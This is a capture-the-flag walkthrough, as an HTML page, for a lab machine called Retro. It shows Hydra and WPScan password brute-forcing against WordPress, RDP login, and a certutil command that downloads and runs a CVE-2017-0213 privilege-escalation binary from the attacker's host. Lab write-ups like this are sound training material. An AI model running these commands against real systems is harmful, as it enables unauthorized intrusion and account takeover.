<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>Retro - Walkthrough</title>
<style>
:root{--text:#24292f;--muted:#57606a;--border:#d0d7de;--code:#f6f8fa;--link:#0969da}
*{box-sizing:border-box}
body{max-width:960px;margin:0 auto;padding:40px 24px 64px;color:var(--text);font:16px/1.65 -apple-system,BlinkMacSystemFont,"Segoe UI",Helvetica,Arial,sans-serif}
h1{font-size:2em;padding-bottom:.3em;border-bottom:1px solid var(--border)}
h3{font-size:1.35em;margin-top:2em;padding-bottom:.3em;border-bottom:1px solid var(--border)}
h4{margin-top:1.5em}
pre{overflow-x:auto;padding:16px;border:1px solid var(--border);border-radius:6px;background:var(--code);line-height:1.45}
code{font-family:ui-monospace,SFMono-Regular,Consolas,"Liberation Mono",monospace;font-size:.9em}
a{color:var(--link);text-decoration:none}a:hover{text-decoration:underline}
.note{color:var(--muted)}
@media(max-width:600px){body{padding:24px 16px}}
</style>
</head>
<body>
<h1>Retro</h1>

<h3>Reconnaissance</h3>
<p>As always, we begin with an Nmap scan to identify open ports and running services:</p>
<pre><code class="language-bash">nmap -sC -sV -Pn &lt;target-ip&gt;</code></pre>
<p><strong>Scan Results</strong></p>
<pre><code class="language-text">80/tcp    open    http
3389/tcp  open    ms-wbt-server</code></pre>
<h4>Identified Services</h4>
<p><em><strong>HTTP<br>RDP</strong></em></p>
<p>The scan reveals only two open ports: HTTP (80) and RDP (3389).</p>
<p>Visiting the web server displays a default Windows Server page, which does not provide any useful information.</p>
<p>Time to begin enumeration.</p>

<h3>Web Enumeration</h3>
<p>First, we perform directory enumeration using Feroxbuster:</p>
<pre><code class="language-bash">feroxbuster -u http://&lt;target-ip&gt;/ -w /usr/share/dirbuster/wordlists/directory-list-2.3-medium.txt</code></pre>
<h4>Interesting Discovery</h4>
<pre><code class="language-text">http://&lt;target-ip&gt;/retro/
http://&lt;target-ip&gt;/retro/wp-content/themes/</code></pre>
<p>The discovered directories suggest that the target is hosting a WordPress installation.</p>
<p>Browsing to the <code>/retro/</code> directory confirms the presence of a WordPress website.</p>

<h3>WordPress Enumeration</h3>
<p>Whenever I discover a WordPress installation, one of the first tools I use is WPScan.</p>
<p>We begin by enumerating the WordPress installation:</p>
<pre><code class="language-bash">sudo wpscan --url http://&lt;target-ip&gt;/retro/ --enumerate --api-token &lt;api-token&gt;</code></pre>
<p>While WPScan is running, we also manually explore the website.</p>
<p>During our investigation, we discover a post published by a user named:</p>
<pre><code class="language-text">wade</code></pre>
<p>This makes Wade a potential username for authentication. WPScan also helps confirm the existence of this user.</p>

<h3>Brute Forcing WordPress Credentials</h3>
<p>Now that we have identified a valid username, we can attempt to recover Wade's password.</p>
<p>There are several approaches we can take.</p>
<h4>Method 1: WPScan with XML-RPC</h4>
<p>WPScan supports password attacks through the XML-RPC interface:</p>
<pre><code class="language-bash">sudo wpscan --password-attack xmlrpc -t 20 -U wade -P /usr/share/wordlists/rockyou.txt --url http://&lt;target-ip&gt;/retro/</code></pre>
<h4>Method 2: Custom Wordlist with CeWL</h4>
<p>Instead of using a generic wordlist, we can create one based on the website's content:</p>
<pre><code class="language-bash">cewl -w passwords.txt http://&lt;target-ip&gt;/retro/</code></pre>
<p>This generates a custom wordlist containing words discovered on the website.</p>
<p>We can then use Hydra to test the generated passwords against the WordPress login form:</p>
<pre><code class="language-bash">hydra -l wade -P passwords.txt &lt;target-ip&gt; http-post-form "/retro/wp-login.php:log=^USER^&amp;pwd=^PASS^&amp;wp-submit=Log+In&amp;redirect_to=%2Fretro%2Fwp-admin%2F&amp;testcookie=1:S=Location"</code></pre>
<h4>Method 3: Hydra with RockYou</h4>
<p>Alternatively, we can use the classic RockYou wordlist directly:</p>
<pre><code class="language-bash">hydra -l wade -P /usr/share/wordlists/rockyou.txt &lt;target-ip&gt; http-post-form "/retro/wp-login.php:log=^USER^&amp;pwd=^PASS^&amp;wp-submit=Log+In&amp;redirect_to=%2Fretro%2Fwp-admin%2F&amp;testcookie=1:S=Location"</code></pre>
<p>Eventually, we successfully discover Wade's password!</p>

<h3>Gaining Initial Access</h3>
<p>With the credentials recovered, we can now attempt to connect to the machine through Remote Desktop Protocol.</p>
<p>From Kali, we use:</p>
<pre><code class="language-bash">xfreerdp /v:&lt;target-ip&gt; /u:wade /p:&lt;password&gt;</code></pre>
<p>The connection succeeds, and we gain access to the machine as the user:</p>
<pre><code class="language-text">wade</code></pre>
<p>We now have initial access to the Windows machine and can retrieve the user flag.</p>

<h3>Windows Enumeration</h3>
<p>With an initial session established, the next step is to enumerate the Windows machine and identify potential privilege escalation vectors.</p>
<p>I start by collecting basic system information.</p>
<p><strong>System Information</strong></p>
<pre><code class="language-cmd">systeminfo</code></pre>
<p><strong>Logged-in Users</strong></p>
<pre><code class="language-cmd">query user</code></pre>
<p><strong>Current User</strong></p>
<pre><code class="language-cmd">echo %USERNAME%</code></pre>
<p><strong>Current User Privileges</strong></p>
<pre><code class="language-cmd">whoami /priv</code></pre>
<p><strong>Current User Group Membership</strong></p>
<pre><code class="language-cmd">whoami /groups</code></pre>
<p><strong>Enumerate Local Users</strong></p>
<pre><code class="language-cmd">net user</code></pre>
<p><strong>Enumerate Local Groups</strong></p>
<pre><code class="language-cmd">net localgroup</code></pre>
<p>During enumeration, we discover that the machine is running the following Windows build:</p>
<pre><code class="language-text">10.0.14393 N/A Build 14393</code></pre>
<p>This build is associated with <strong>CVE-2017-0213</strong>, a Windows privilege escalation vulnerability.</p>
<p>Exploit repository: <a href="https://github.com/WindowsExploits/Exploits/tree/master">WindowsExploits/Exploits</a>.</p>

<h3>Privilege Escalation – CVE-2017-0213</h3>
<p>Since the machine is running a potentially vulnerable Windows build, we investigate whether CVE-2017-0213 allows us to escalate our privileges.</p>
<p>For this purpose, we use a precompiled 64-bit exploit binary:</p>
<pre><code class="language-text">CVE-2017-0213_x64.exe</code></pre>

<h3>Transferring the Exploit</h3>
<p>First, we start a simple HTTP server on our Kali machine:</p>
<pre><code class="language-bash">python3 -m http.server 8000</code></pre>
<p>Next, from the Windows machine, we download the executable using Certutil:</p>
<pre><code class="language-cmd">certutil -urlcache -f http://&lt;kali-ip&gt;:8000/CVE-2017-0213_x64.exe CVE-2017-0213_x64.exe</code></pre>
<p>Once the transfer is complete, we execute the binary in our isolated lab environment.</p>
<p>The exploit successfully executes, and we obtain elevated privileges.</p>
<p>We can verify our current security context using:</p>
<pre><code class="language-cmd">whoami</code></pre>
<p>The privilege escalation is successful, giving us access to administrator-level resources.</p>

<h3>Administrator Access</h3>
<p>With elevated privileges obtained, we can now access the administrator's resources and retrieve the final flag.</p>
<h4>Flag Captured</h4>
<p class="note">Add your final flag screenshot here, for example: <code>images/retro-root.png</code>.</p>
</body>
</html>
